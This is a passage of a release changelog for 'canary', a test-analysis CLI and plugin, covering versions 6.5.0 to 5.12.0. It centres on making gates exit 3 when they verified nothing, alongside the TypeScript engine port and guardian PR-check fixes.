- **`fast-uri` 3.1.4 -> 3.1.5, `@hono/node-server` 1.19.15 -> 2.0.12, `postcss`
  8.5.22 -> 8.5.25** (#546). Closes five of the seven open alerts, including
  both high-severity `fast-uri` ones. All transitive; the `postcss` half is
  dev-only, which is why hono needed the separate follow-up above.

### Notes for consumers

- **The linter reports much less now, and that is the point.** If you gate on
  `review-test` or the static linter, expect the finding count to drop sharply —
  LINT-005 is scoped to timing values, LINT-006 sees `node:assert` and helper
  assertions, and none of the per-line rules read the inside of a multi-line
  string any more. Nothing was suppressed to get there; each change removed a
  class of finding that was never actionable. A baseline or ratchet pinned to
  the old counts will need refreshing downward.
- **Two CI checks start reporting for the first time.** The Entropy Scan and the
  architecture gate were both failing or matching zero files while showing
  green. They now produce real findings (718 and 2 respectively, the latter
  already fixed). Both remain non-blocking until triaged.

## [6.5.0] - 2026-08-03

The **denominator** release. v6.4.0 turned "a check that verified zero items has
abstained, not passed" into a rule and applied it to the first two layers; this
one finishes the sweep across every remaining surface, and closes #508.

Sixteen more commands now report how many items they actually verified. The
subtle half is that the denominator is almost never the finding count: zero
flaky tests across 500 runs is a healthy fleet, while zero across zero runs is
an absent measurement, and the two used to print the same line. Separating them
is what most of this release is.

### Added

- **`canary doctor` reports its denominator** (#508, #505). The summary names
  what actually ran and what was skipped —
  `All 7 run check(s) passed (2 skipped: smoke-test, api-reachable)` — instead
  of `All checks passed.` over a run where every check was skipped. `--json`
  gains `checked`, `skipped`, and `abstained`; `allPassed` is now `false` on an
  abstained run. Zero runnable checks exits **3**.
- **`NdjsonHistoryStore.countRuns()`** — the denominator probe every
  history-backed report consults. `AsyncHistoryStore.countRuns?()` is
  deliberately **optional**: a backend that cannot report how many runs it holds
  (today, the remote Supabase store) keeps benefit-of-the-doubt rather than
  abstaining. An unknown denominator is not a zero one.
- **Two ADRs** recording the doctrine's load-bearing decisions:
  [0009 — exit 3 reserved CLI-wide](docs/knowledge/decisions/0009-exit-3-reserved-for-abstained.md)
  and
  [0010 — the conformance registry is the canonical gate list](docs/knowledge/decisions/0010-conformance-registry-as-gate-registry.md).
  `AGENTS.md` gains the doctrine plus a **new-gate checklist**.
- **Conformance registries, one per runtime layer** — 24 rows total (15 engine,
  3 npm, 6 skill). Every row collapses a command's denominator and runs the
  **real command**, asserting both the loud outcome and the absence of the old
  success copy. A new gate is not done until it has a row.
- **The npm package's test suite now runs in CI.** It ran in _zero_ jobs before:
  `release.yml` built the package at tag time but never tested it, so a
  regression in `doctor`, the overlay commands, or the MCP bin reached npm
  unchallenged.

### Fixed

- **`history summary` fabricated a pass rate over an empty sample** (#508). Zero
  recorded runs printed `avg pass rate: 0.0%` — the most misleading shape in the
  audit, since 0% reads as catastrophe rather than as absence. It now says the
  rate is unknown.
- **`analyze` and `history` reports abstained on the wrong denominator** (#508).
  They keyed off result rows, so a healthy fleet with 500 recorded runs and zero
  flaky tests was indistinguishable from an empty store. They now consult the
  **run count**, which is the only thing that separates "clean" from "unknown".
- **`analyze area-health` always presented a template as a measurement** (#508).
  It builds its report from a hardcoded empty row set, so it rendered "no area
  health data" no matter how much history existed. It now abstains
  unconditionally; wiring a real row set is tracked separately.
- **`guardian author-plan` on an empty diff answered "do not block"** (#508, the
  #456 class). It emitted `block: false, authored_count: 0` and exited 0 — "we
  examined nothing, therefore do not block". The payload now carries `checked`
  and `abstained`; the exit stays 0 (it is an authoring aid, not the gate) and
  stdout stays a single parseable object.
- **`history timeline` conflated "no history for this test" with "no history at
  all"** (#508). Both rendered identically; the empty store now abstains.
- **`review-test` / `flake-check` reported a clean bill of health over zero
  scanned files** (#508) — now exit **3**. Same for `canary-blackhawk` /
  `canary-savant` (advisory; `--strict` inherits exit 3) and `canary-katana` on
  an empty diff.
- **`canary overlay lint` called an empty overlay clean** (#508). Linting zero
  skills now abstains instead of printing `0 skill(s) — no issues`.
- **`guardian.yml` treated every non-zero exit as a failure** (#508). It now
  handles exit 3 distinctly — annotate and pass, since a docs-only PR has
  nothing to gate — while exit 1 stays red. The two `continue-on-error` steps in
  `harness-quality.yml` now annotate on failure instead of going quietly green.

### Gates that got louder

Every surface below can now exit **3** (`abstained`) or print an unmissable
abstention line where it previously reported success over a **zero denominator**
— a check that verified nothing rendering as a pass. Exit 3 is reserved CLI-wide
for this meaning and nothing else
([ADR 0009](docs/knowledge/decisions/0009-exit-3-reserved-for-abstained.md)).

**A new exit 3 in your pipeline is the doctrine working, not a regression.** It
means that command was already verifying nothing — you just could not see it.
Handle it distinctly from exit 1: `1` is a real finding, `3` is an empty input.

| Surface                                                               | New behavior                  | When it fires                                       | Shipped |
| --------------------------------------------------------------------- | ----------------------------- | --------------------------------------------------- | ------- |
| `migrate --check`                                                     | exit **3**                    | zero skills matched the resolved shape              | v6.4.0  |
| `migrate` (dry run)                                                   | loud abstention               | nothing left to migrate                             | v6.4.0  |
| `guardian pr-check`                                                   | exit **3**                    | empty diff, or every unit filtered out              | v6.4.0  |
| `guardian harden-gate --apply`                                        | exit **3**                    | zero observed check contexts on the branch          | v6.4.0  |
| `guardian analyze`                                                    | warns, exit 0                 | spec diff contains zero endpoints                   | v6.4.0  |
| `guardian validate-coverage`                                          | warns, exit 0                 | valid document with zero `files` entries            | v6.4.0  |
| `doctor`                                                              | exit **3**                    | every check skipped, or no check registered         | 6.5.0   |
| `overlay lint`                                                        | warns, exit 0                 | overlay ships zero skills                           | 6.5.0   |
| `review-test`                                                         | exit **3**                    | directory matched zero test files                   | 6.5.0   |
| `flake-check`                                                         | exit **3**                    | directory matched zero test files                   | 6.5.0   |
| `analyze` (flaky/spikes/common-failures/regression-candidates/digest) | warns, exit 0                 | zero runs recorded                                  | 6.5.0   |
| `analyze area-health`                                                 | warns, exit 0                 | always — its row set is hardcoded empty             | 6.5.0   |
| `history flaky`                                                       | warns, exit 0                 | zero runs recorded                                  | 6.5.0   |
| `history summary`                                                     | warns, exit 0                 | zero runs (previously reported a fabricated `0.0%`) | 6.5.0   |
| `history migrate`                                                     | warns, exit 0                 | zero runs migrated                                  | 6.5.0   |
| `canary-blackhawk` / `canary-savant`                                  | warns; **`--strict` exits 3** | zero files scanned                                  | 6.5.0   |
| `canary-katana`                                                       | warns; **`--strict` exits 3** | the diff was empty                                  | 6.5.0   |
| `history timeline`                                                    | warns, exit 0                 | zero runs recorded (vs. an unknown test)            | 6.5.0   |
| `guardian author-plan`                                                | warns, exit 0                 | empty diff; `checked`/`abstained` now in the JSON   | 6.5.0   |

Audited and deliberately **unchanged**: `heal-test` (its denominator is always
exactly 1) and `skills run` (its exit ladder already used 3 for a refusal to
invoke, which is an abstention). Both carry conformance rows recording the
classification.

`--json` surfaces gain `checked` and `abstained` additively. Where the payload
is a bare array with nowhere to put them, stdout stays byte-identical and the
notice goes to **stderr**, so existing parsers are unaffected.

### Notes for consumers

If a pipeline step newly exits **3**, that command was already verifying nothing
— the exit code is the first time it has been able to say so. Treat `3` as
"empty input, nothing checked" and `1` as "a real finding"; collapsing them back
into "non-zero" reintroduces exactly the blindness this release removes.

## [6.4.0] - 2026-08-02

The **silence** release. Every fix here is the same defect wearing a different
coat: a surface that reported success while verifying nothing. A gate that
matched zero skills and exited 0. A declared list that parsed as empty and
migrated nothing. An MCP server the plugin manifest has advertised since v6 that
was never shipped. Detectors so noisy their real findings were unreadable, and
an advisory CI step nobody read. Canary ran effectively broken in a consuming
repo for ~7 weeks and no surface said so.

This release starts turning that into a rule rather than a series of one-off
fixes: **a check that verified zero items has abstained, not passed.**

### Added

- **No-silent-abstention — Wave 1 machinery** (#508):
  `ts/src/core/gate-result.ts` is the doctrine's load-bearing helper —
  `GateResult`, `EXIT_ABSTAINED = 3` (now reserved CLI-wide), and
  `gateOutcome(result, kind, opts?)`. Gates exit 3 on a collapsed denominator,
  advisory surfaces warn loudly at exit 0, and skipped entries always render
  rather than folding into "passed". Hardened so the helper cannot be talked out
  of abstaining: invalid denominators (`NaN`, negative) abstain rather than
  pass, findings always outrank abstention, and skip names are control-char
  sanitized so a crafted skill name cannot inject ANSI into a gate summary.

  A **conformance registry** (`ts/test/gate-conformance.test.ts`) is the part
  meant to outlive Wave 1: the canonical table of every gate and its
  zero-denominator behaviour, with fixtures that collapse the denominator
  through the real CLI. New gates join the table rather than re-deciding the
  question. Seeded with `migrate --check` (gate) and `migrate` dry-run
  (advisory); #503's shipped `FreshnessReport` is retrofitted onto the helper
  with byte-identical output, pinned by a coupling assert.

  Waves 2–5 (guardian, doctor/npm layer, the `review-test` / `flake-check` /
  `analyze` / `history` long tail, and CI-template annotations) follow.

- **Savant inline suppression pragma** (#496):
  `savant-ignore <RULE>[,<RULE>] -- reason`, matching blackhawk's #393 pattern —
  same-line and preceding-line binding, **mandatory reason** (a reason-less
  pragma does not parse, because suppression is a decision and not an evasion),
  wrong-rule pragmas inert, and suppressed findings surfaced in their own count
  and in `summary.suppressed` rather than silently dropped.

  One deliberate divergence from blackhawk, and it was not optional: savant's
  pragma parser applies the anchor-in-string guard from #495, so a
  `savant-ignore` whose text begins inside a string literal is not a
  suppression. Without it, test data describing a pragma would suppress real
  findings.

- **Dogfooding goes strict in CI** (#485): blackhawk and savant now run over
  canary's own suites with `--strict` in the `Skills (JS)` job, replacing a
  single advisory step. An advisory gate whose findings nobody reads is the #413
  dynamic reproduced in our own CI — strict is what pins the triaged-to-zero
  state. Both scanners now skip `fixtures/`, `__fixtures__/`, `__mocks__/` and
  `testdata/` during discovery: a file under `fixtures/` never _runs_ as a test,
  so a temporal smell in it is a property of the data, not a defect.

### Fixed

- **Detector false-positive rates of ~80%** (#493): blackhawk went 15 findings →
  **3**, savant 56 → **7**, on canary's own suites. The obvious fix — strip
  string literals before matching — _breaks real detection_, because blackhawk's
  `LOCAL_TZ` rule deliberately matches the `%z` inside `strftime('…%Z')` quotes.
  A match is instead rejected only when its **anchor token's start index** falls
  inside a string literal, so `pyFile('time.sleep(1)')` is rejected while
  `d.strftime('%Y %Z')` is kept, and `${…}` interpolation is scanned as code.

- **Testkits leaked caller-supplied env overrides** (#497): both CLI testkits
  snapshotted only their fixed `*_ENV_KEYS` lists before mutating, but the `env`
  option applies **arbitrary** caller keys — so an off-list override leaked into
  `process.env` for every later test in the worker. A latent order-dependence
  bug in the testkits of the tool that exists to catch order-dependence bugs,
  and the dogfooding program's second real catch once #495 gave savant the
  precision to see it.

- **`canary_shape` override discarded in monorepos** (#502): `detectFramework`
  honored the explicit `.canary/company.json` override only inside the root
  `_CONFIG_PROBES` loop, so in any repo with no root framework config — i.e.
  every monorepo — user intent was silently dropped and shape resolved to
  `unknown`, making overlay adoption impossible with no repo-side workaround.
  Detection is now split: `probeFramework` runs the unchanged probe tiers and
  `detectFramework` applies the explicit shape unconditionally on top. The
  pre-existing override test covered only the branch that already worked.

- **`migrate --check` exited 0 having verified nothing** (#503): a resolved
  shape matching **zero** overlay skills rendered abstention as success, so any
  shape-detection regression made the gate permanently green. It now exits
  **3**, distinct from 0 (in sync), 1 (drift) and 2 (local edits); `--json`
  gains `checked` and `abstained`, and the markdown says what to fix.

- **Overlay lint and migrate disagreed on what a `SKILL.md` declares** (#501):
  three parser divergences, all reconciled toward tolerating standard YAML.
  Plain multiline `description:` scalars parsed as empty, so lint reported ~20
  healthy skills as missing a description. Custom `deploy_to` shapes
  hard-errored in lint while migrating fine, and are now a typo-guard warning.
  Most costly: when prettier rewrapped an over-long `install_workflows` flow
  list onto a continuation line, the parser read it as **empty** and migrate
  silently installed zero workflows while everything stayed green. Wrapped flow
  lists and block sequences now parse, and an unterminated list is a loud parse
  diagnostic — a non-empty declaration can no longer read as a silent empty one.

- **The plugin's MCP server was never shipped** (#507): `plugin.json` has
  declared `mcpServers.canary-mcp.command = "canary-mcp"` since v6, but the npm
  package ships only the `canary` bin — so the plugin's MCP server, and the
  three bundled agents whose only tools are `mcp__canary__*`, have been dead on
  every plugin install since the TS cutover. Adds `npm/bin/canary-mcp.js`, a CJS
  wrapper that dynamic-imports the bundled ESM engine and awaits `runStdio()`.
  All failure paths write to stderr only, so stdout stays a clean JSON-RPC
  stream.

- **`canary feedback` payload defects** (#506): `version` reported `"unknown"`
  (the pilot stub — it now comes from the same source `canary -V` prints); the
  `python` key carried `process.version` and was actively misleading now the
  Python engine is retired, so it is renamed `runtime`; and titles were hard-cut
  mid-word at 60 code points, now breaking at the last word boundary inside the
  budget with an ellipsis, astral-safe slicing preserved.

- **Savant's `detectFramework` tests were not hermetic** (#511): two phase-4
  tests injected the `exists` seam (step 3, config markers) but not `readdir`
  (step 2, directory scan), so the scan ran against the real cwd — any checkout
  with a `tests/` directory containing `.py` files resolved `pytest` before the
  mocked probe was consulted, false-failing both. Clean CI passed, so it bit
  only local development with a dirty tree. Both fs seams are now documented in
  the `detectFramework` JSDoc, which previously omitted `readdir` entirely.

## [6.3.0] - 2026-07-29

Two live user-facing fixes plus the overlay-adoption feature. Both fixes are for
failures that were **silent** — a shipped feature permanently disabling itself,
and a usage request mutating the working tree.

### Added

- **Workflow templates install during `canary migrate`** (#459): an overlay
  skill may declare `install_workflows: [templates/<file>.yml]` (optionally
  `<shape>:`-prefixed to pick a variant, plus a `workflow_template_version`) and
  `migrate` installs the template into the consuming repo's
  `.github/workflows/`. Previously the template bytes did reach the consumer —
  whole skill directories are copied — but sat inert under `.canary/skills/`, so
  adopting repos ended up with skills and no running guardian.

  **A consumer's CI is theirs.** Unlike deployed skills, which the overlay owns
  one-way (#334), a workflow that differs from the template is **reported and
  never overwritten**; `--force` is the deliberate opt-in. Workflow status also
  never changes the `migrate --check` exit code, so the gate cannot nag about a
  hand-tuned workflow. The template version recorded in
  `.canary/skills/.deploy-manifest.json` is what lets a corrected template (e.g.
  the #369 guardian gate that silently no-ops) be offered to repos that already
  adopted a broken one.

- **`coverage_report_path` / `sut_controllers_path` in `.canary/company.json`**
  (#459): repo-relative pointers for generated workflow YAML. Both are validated
  as repo-relative — an absolute path or one containing `..` is dropped with a
  warning, since the value is interpolated into generated CI.

### Fixed

- **Guardian — Tier-2 authoring no longer disables itself permanently** (#456):
  the stage-and-block-once loop guard had two halves and only one survived. The
  half that CLEARED the `canary-guardian-authored` sentinel on the next commit
  was deleted as dead code in #449, and nothing replaced it — so once the
  guardian authored tests in a clone **even once**, authoring was silently dead
  in that clone forever, with `author-plan` reporting a `loop-guard` skip that
  claimed "this run" while meaning _forever_. The sentinel now records `HEAD`
  and the guard fires only while `HEAD` still matches, so committing the staged
  tests re-enables authoring with no manual step. Every failure path (absent,
  unreadable, malformed, unresolvable `HEAD`) **fails open** — the original bug
  was fail-closed-forever, so a fix preserving that shape would not have been a
  fix.
- **Skill CLIs — `--help`, unknown flags, and value arity restored** (#472): the
  Python→JS ports dropped argparse and with it three behaviours. Six skill CLIs
  now share one contract — `--help`/`-h` to stdout at exit 0, unknown flag →
  `unrecognized arguments:` at exit 2, missing/invalid value → exit 2, and
  `--flag=value` accepted.

  Three of the bugs found were worse than the one reported.
  **`canary-katana --help` ran the full scan and wrote
  `.canary/quarantine.json`** — a usage request mutating the working tree.
  **`canary-savant --seed` silently fell back to a random seed** on a missing
  _or_ invalid value, and truncated `9007199254740993` to `…992`, so the seed
  used differed from the seed asked for. **`canary-test-reporter` discarded
  typed arguments at exit 0** while reporting success. Three CLIs also shipped
  non-executable, so `canary skills run <skill> -- --help` failed with a bare
  exit 1 and no output.

  `canary-shadow` is deliberately **not** covered — it needs a contract decision
  rather than a fix (#478).

## [6.2.0] - 2026-07-29

A **guardian-correctness** release. Three of the four fixes address failures
that were _silent_ — a gate that reported success without ever evaluating
anything, a comment that could vanish on large PRs, and findings that could
never have been true. Also lands the first reachability primitive and closes a
long-standing gap where the wiki described an engine that had not existed since
v3.0.

### Added

- **Reachability sweep primitive** (#452): `ts/src/analysis/reachability.ts` — a
  generic crawl primitive that enumerates links on a surface and asserts each
  resolves, with a configurable external-host allowlist (matching subdomains but
  never lookalikes). Catches dangling routes and 404s that targeted tests never
  look for.

  Its defining property is that **a dead link and a slow link are never
  confusable**. A 404 is `broken` and is a defect; a timeout, DNS failure, or
  refused connection is `unreachable` and is explicitly _inconclusive_ — carried
  with its reason and never asserted on. Conflating the two is how a broad sweep
  becomes a flaky test teams learn to ignore. The same principle separates 5xx
  (`server-error` — the target exists and is unwell) and 401/403 (`ok` —
  auth-walled, not missing). Ships with `createHttpProbe`, so callers do not
  re-implement (and quietly lose) that distinction themselves.

- **Guardian — `canary.guardian.pr.heuristicExclude`** and a repeatable
  `--heuristic-exclude <glob>` flag (#413), suppressing the heuristic tier for
  paths a naming heuristic cannot judge, without dropping them from the gate
  entirely the way `skipGlobs` does.
- **`canary-ci-ready` scores suite runtime against perf baselines** (#338): with
  the harness MCP available, check 5 compares p95 to `get_perf_baselines` and
  records the run back, instead of judging against an absolute clock that cannot
  tell a suite that always took 11 minutes from one that regressed to it. "No
  baseline yet" is a **skip** (baseline capture), not a failure.
- **`canary-test-pipeline` probes harness once** in Phase 0 and threads the
  verdict, then writes its health report to `.harness/analyses/` (#338).
  Per-phase rediscovery allowed a _mixed-fidelity_ run whose report was
  comparable to nothing.
- **CI: Markdown code-fence guard** (`scripts/check_doc_fences.mjs`) and **wiki
  Mermaid render check** — two failure modes that were previously silent.
- **Pre-commit prettier gate** mirroring the exact `format:check` CI runs, for
  the packages a commit touches.

### Fixed

- **Guardian — `pr-check` no longer silently no-ops in CI** (#369): with
  `--diff` omitted it ran a bare `git diff` (working tree vs. index), which is
  **empty on a clean `actions/checkout`** — so the gate scoped zero paths,
  exited 0, and posted nothing. An adopting repo saw a green check that had
  never evaluated a PR (confirmed across ~5 real downstream PRs). In CI an
  omitted `--diff` now resolves the PR diff from the base ref and runs
  `git diff <base>...HEAD` — the triple-dot merge-base form, so commits landing
  on the base branch mid-PR are excluded. When no base rev resolves **and** the
  fallback yields zero paths, the run warns loudly instead of reporting success.
- **Guardian — heuristic tier no longer manufactures gaps on non-source paths**
  (#413): for a config dotfile or lockfile there are no symbols and no test will
  ever name it, so the heuristic verdict was **structurally always "uncovered"**
  — a guaranteed false positive. Every 👎 on such a finding also drove
  `precision = TP / (TP + FP)` down, holding a repo below its soft→hard
  promotion bar for findings that could never have been true. Suppression is
  scoped to the **tier**, never the path: a coverage- or graph-verified finding
  on the same file still fires.

  **Behaviour change:** the extension floor is not config-defeatable —
  `skipGlobs: []` re-admits a lockfile to the gate but no longer produces a
  heuristic finding on it.

- **Guardian — sticky comment no longer risks exceeding GitHub's size limit**
  (#457): GitHub rejects a body over 65,536 characters and the post path reports
  that as "could not post", so a large PR silently produced nothing. Rows now
  fill against a 60,000-char budget in severity order — a critical finding is
  never dropped to make room for a low one — with an overflow line pointing at
  the analysis record, which is never truncated.
- **Guardian — comment no longer prints every path twice** (#458): findings
  rendered `path (path)`. The comment is also restructured into a table with a
  plain-English confidence footnote and an actionable header.
- **`canary_shape` is no longer reported as an ignored unknown field** (#459):
  it decides which overlay skills deploy, so warning that it was "ignored" told
  adopters the one field driving their adoption did nothing.
- **Corrupted code fences in four shipped docs** (#464): a fence closed with a
  language tag opens a _new_ block, so the rest of the document renders as code.
  `canary-critical-areas` had ~100 lines — its entire scoring methodology —
  swallowed this way.

### Documentation

- **`Architecture-Deep-Dive` corrected** (#465): the canonical architecture page
  described an in-process orchestrator calling an LLM — removed in **v3.0** —
  contradicted itself two paragraphs apart, pointed at a module that does not
  exist, and documented a `_sanitize_extension` security layer that is absent
  from the codebase. Rewritten around the real boundary (deterministic
  model-free engine; LLM judgement in the host session), with Mermaid diagrams
  for engine architecture, data flow, and the guardian `pr-check` flow.
- **PR-guardian guide corrected**: it documented the pre-commit surface as
  running via `hooks/guardian_precommit.py`, deleted as dead code in #449. Also
  discloses a live limitation — the authored-sentinel is never cleared, so
  Tier-2 authoring stops after its first run in a clone (tracked in #456).
- **AGENTS.md**: new **Diagrams** convention; the "TypeScript pilot" section
  corrected (the migration finished in v6 — `ts/` _is_ the engine).

## [6.1.0] - 2026-07-27

**Python-zero.** Completes the v6 cutover: no Python remains in anything a user
or plugin consumer installs or runs.

### Added

- **`canary-shadow`** — differential parity-testing skill (#447).
- **Removed-symbol guard extended** to flag `agent/` engine references, with the
  doc drift it found fixed in the same change (#450).

### Changed

- **Plugin hooks ported Python → Node ESM** (#449) — `block-no-verify`,
  `protect-config`, `quality-gate`, `pre-compact-state`, and the shared
  `_harness_dedup` helper, each parity-verified against its original. This
  removed the last Python that **plugin users** would have needed installed.
- **The four maintenance scripts ported Python → Node** (#448).

### Removed

- `hooks/guardian_precommit.py` and `check-proprietary.py`, deleted as dead code
  — unwired, with no live config referencing them (#449). **Note:** the guardian
  authored-sentinel loop guard depended on the former to clear it; that half was
  not replaced. See #456.

## [6.0.0] - 2026-07-27

**The TypeScript engine ships.** The Python engine is retired and the npm
package now bundles and runs the TS engine directly.

### Added

- **The full engine port**, landed as waves: guardian API-diff, coverage,
  pr-comment/hard-gate, and pr-check (#426–#429); the core clusters — env/CI
  detection, reporting/feedback/validation, scaffolder/skill-registry,
  workflow-discovery/ticket-updater, company-knowledge/migrator (#430–#436);
  then the guardian CLI (#438), the MCP server (#439), and the main CLI (#440).
- **Golden-parity harness** extended across detection, pattern-healer, reporter,
  scaffolder, feedback, config-validation, and workflow-discovery (#437).
- **TestTracker ingest reporter** (#420).

### Changed

- **BREAKING — the engine is TypeScript** (#442, #446). `agent/` is deleted,
  pytest is dropped, and the npm package ships `ts/` → `npm/dist/engine/`.
- **BREAKING — no per-OS binary and no PyPI package.** The PyInstaller spec and
  the PyPI publish job are gone; **npm is the sole distribution channel**. This
  also removed the ~29 MB postinstall binary download that could hang an
  `npm install` for over 20 minutes (#379).
- `npm` `files` narrowed to `bin/canary.js` so no stray binary can ship (#443).

## [5.15.0] - 2026-07-25

A large **additive** release centered on the PR guardian and the completion of
the skill-side move to Node. The `canary` CLI is unchanged and still runs on
Python — the one behavior change is that the **bundled skills now require
`node>=20`** instead of `python3` (they are agent-invoked; the skill runner
honors each skill's `requires:`). The engine's own Python→TS migration continues
in the `ts/` sandbox and is reserved for a future major.

### Added

- **Guardian — Cobertura coverage** (#412): `coverage.xml` is parsed into the
  **coverage-verified** tier, extending the strongest fidelity label to
  Java/.NET/JS-Istanbul pipelines. Pinned to the canonical line-level shape;
  non-Cobertura XML falls through rather than being guessed at.
- **Guardian — coverage-json contract + validator** (#417): the coverage-json
  format the guardian consumes is now a frozen v1 contract
  (`docs/specs/coverage-json-contract.md`), plus
  `canary guardian validate-coverage <file>` — loud where the parser is silent
  (error = coverage lost, warning = degraded), so a producer can gate its CI.
- **Guardian — `canary guardian harden-gate`** (#418): automates the admin step
  of the soft→hard promotion — registers the guardian status check as a required
  check in branch protection (merging, never clobbering), verifies the check
  context actually reports before requiring it, and fails loudly with a manual
  playbook when it can't (no admin scope / unsupported plan).
- **Guardian — advisory weak-test finding** (#419): flags an added test that
  defines a test function but asserts nothing. Advisory (never gates), tuned for
  precision (snapshot/table-driven and `assert`/`expect`/chai/`assert_*`-helper
  tests are not flagged). Toggle `canary.guardian.pr.weakTests`.
- **Framework capability tiers** (#414): `canary frameworks` now shows a
  code-derived support tier per framework — `full` (scaffold + run) /
  `executable` (run only) / `catalog` (listed only) — instead of subjective
  prose, with a drift guard that keeps the tiers honest.
- **`canary-ship` skill** (#415): a review-gated ship gate (parallel adversarial
  review → resolve → commit → PR → merge → watch CI).

### Changed

- **Skills moved to Node** — `canary-savant`, `-blackhawk`, `-katana`,
  `-instrument`, `-fail-fast`, and `-test-reporter` are ported Python→ESM
  (`requires: [node>=20]`); no bundled skill ships Python. Behavior is preserved
  byte-for-byte (themed reporter output, JSON artifacts, digests).
- **Framework scaffolding degrades gracefully** (#414): scaffolding a known
  framework that has no template now returns actionable guidance (and the run
  command) instead of raising; `canary migrate` records it as a follow-up rather
  than reporting a false "migration complete".
- **Coverage-json parsing tightened** (#417): hit counts and line numbers must
  be genuine JSON integers — a stringly-typed or fractional value is rejected
  (loudly, via the validator) rather than silently coerced/truncated.

### Fixed

- **README skills index** synced to the installed skill set and command count
  (#416).
- Docs: warn that the PyPI package (`canary-test-ai`) is not yet published
  (#404).

### Dependencies

- Bump the `npm_and_yarn` group (#391).

## [5.14.0] - 2026-07-22

An **additive** release — no breaking changes. New repo-setup and
customer-facing report-branding surfaces, two `canary-katana` correctness fixes,
and an overlay-doctor scoping fix. Also lands the internal Python→TS engine
migration (isolated `ts/` sandbox; the shipping product is unchanged).

### Added

- **`canary setup`** — top-level alias for the `company-knowledge init` wizard,
  so repo setup is discoverable from `canary --help`. Bare `canary init` (no
  framework) now prints a setup-vs-scaffold signpost instead of an arg error,
  and warns when `.canary/company.json` is absent (#344).
- **Brand assets + `report_branding()`** — `.canary/company.json` accepts an
  open `brand` block (recognized keys validated, any extras passed through;
  asset paths resolve relative to the repo).
  `CompanyKnowledge.report_branding()` hands report generators the brand data
  plus a "made with Canary" attribution and an optional voice line
  (`CANARY_NO_FLAVOR` off-switch). Intended to be rendered through the UI-polish
  skills; the engine supplies data, overlays own the pixels (#340).
- **`CANARY_INVOCATION_DIR`** — overlay `doctor.json` `command-succeeds` checks
  now receive the directory `canary doctor` was launched from, so a check can
  validate consuming-repo runtime artifacts rather than only the overlay clone
  (#378).

### Fixed

- **`canary-katana`: survives real monorepos** — the alarm scan no longer
  crashes on non-UTF-8 files under test dirs, and prunes `node_modules`/`.git`/
  build/cache dirs instead of walking the whole tree (which timed out) (#395).
- **`canary-katana`: `.fixme` conversions are quarantines, not deletions** —
  `test.fixme` / `test.describe.fixme` no longer misclassify as removed tests,
  which had fired spurious "last-coverage-removed" alarms (#400).
- **Overlay marketplace install** — the `canary` plugin uses a relative
  `source: "."`, fixing a misleading "source type not supported" install failure
  (#376).

### Internal

- Python→TypeScript engine migration, subsystems 1–4 (analysis, history, core
  framework-recommendation, core scanners) ported into an isolated, parity-
  tested `ts/` workspace behind a new `ts-validate` CI job. The shipping Python
  engine is unchanged (#388, #389, #392, #394).
- Ratcheting engine coverage gate in CI (#386); `actions/setup-node` bumped to
  v7 (#322).

## [5.13.0] - 2026-07-22

An **additive** release — no breaking changes. Ships the first batch of
BoP-themed test-intelligence skills plus a hook-scoping fix.

### Added

- **`canary-katana` skill** — deleted-test quarantine. Scans a diff for removed
  or skipped tests, records them in a ledger, and raises a severity-ranked alarm
  when a deletion removes the last coverage of a critical area (by name match or
  directory heuristic). Ships with a CLI (`--diff-file`, `--critical-areas`,
  `--json`, `--strict`).
- **`canary-blackhawk` skill** — flaky-test anti-pattern scanner. Flags
  flakiness-inducing patterns in test code (real `sleep`-based delays,
  local-timezone dependence, and related smells) with a CLI and JSON output.

### Fixed

- **format-check hook no longer blocks out-of-repo writes.** Files edited
  outside the project root (e.g. `~/.claude` memory or scratchpad writes) are
  now skipped instead of failing the hook. Symlinked project roots are
  normalized so in-repo files are still linted (#380).

## [5.12.0] - 2026-07-20

A large **additive** release — no breaking changes. The `canary doctor`
`--persona` flag was renamed to `--audience`, but `--persona` (and the
`persona:` doctor-manifest field) keep working as legacy aliases.

### Added

- **`canary doctor --json`** — a machine-readable report
  (`{ version, checks, allPassed, warnings }`) on stdout, with a documented
  canary-owned contract. The human report no longer claims parity with
  `harness doctor` — only the top-level `allPassed` intentionally matches.
- **Overlay skill-name conflict detection + declared precedence** — when two
  overlays ship the same skill name, a numeric `precedence` in `overlays.json`
  decides the winner (higher wins). `canary overlay list --conflicts` reports
  collisions, and `canary doctor` fails on an unresolved one. Both runtimes
  resolve the same winner.
- **Skill runtime-requirement verification** — skills declare
  `requires: [python3>=3.10, node>=20]` in frontmatter; `canary doctor` verifies
  the tools are installed (and new enough) for every installed skill.
- **`canary overlay lint`** — validates an overlay against the authoring
  contract (frontmatter floor, `deploy_to` targets, `cli:` paths, `doctor.json`)
  and exits non-zero on any error, for CI.
- **`canary frameworks`** and **run-command exposure** — a new command dumps the
  framework registry, and `canary recommend --json` now includes the chosen
  framework's `execution_command` (with a `{file}` placeholder) and `ci_flags`.
- **`canary feedback`** — opens a pre-filled GitHub issue with non-sensitive
  context (version/OS/Python/install); never environment variables or file
  contents.
- **`canary migrate --check`** — a no-write overlay freshness gate (exit 0 in
  sync / 1 drift / 2 a deployed skill has local edits; `--json` for CI).
  Deployment is now strictly one-way via a
  `.canary/skills/.deploy-manifest.json` content hash, so an update never
  clobbers local edits.
- **Framework-registry expansion** — five new frameworks (mutmut, WebdriverIO /
  Appium, Hurl, property-testing via fast-check/hypothesis, LLM-eval via
  promptfoo) plus Tier-0 contract repairs (every framework hint now resolves).
- **Context-aware environment detection** — `agent/core/environment_detect.py`
  derives `BASE_URL`, suite type, and an auditable SDET-vs-manual user-level
  signal, surfaced additively as an `environment` block on the MCP
  `analyze_file` response.
- **Harness impact primitives** — `canary-critical-areas` and
  `canary-failure-impact` call harness's `get_impact` / `compute_blast_radius` /
  `get_critical_paths` / `detect_anomalies` when the MCP is present, with the
  grep/`git log` fallbacks preserved.

### Changed

- **`canary doctor --persona` → `--audience`** — ends a semantic collision with
  harness's persona system. `--persona` and the `persona:` manifest field remain
  as documented legacy aliases.
- **Pinned the harness CLI to a major** (`@harness-engineering/cli@9`) across
  all dev-gate workflows, so an upstream rename is a deliberate PR, not a silent
  break.
- Canonicalized capability names across the routing docs; adopted Prettier on
  the hand-maintained `npm/` TypeScript bundle; added long-running-build
  guidance to the suite-executing agents; and added a guard against regeneration
  clobbering canary-local hook edits plus a weekly architecture-timeline
  snapshot.

### Fixed

- **`canary migrate`** no longer misclassifies a skills/docs overlay repo as a
  migratable test suite — the error now distinguishes "not a test project" from
  "no config."
- Isolated the bundled-skill tests from the developer's real `~/.canary`
  overlays, so an installed overlay no longer flakes them.

## [5.11.0] - 2026-07-19

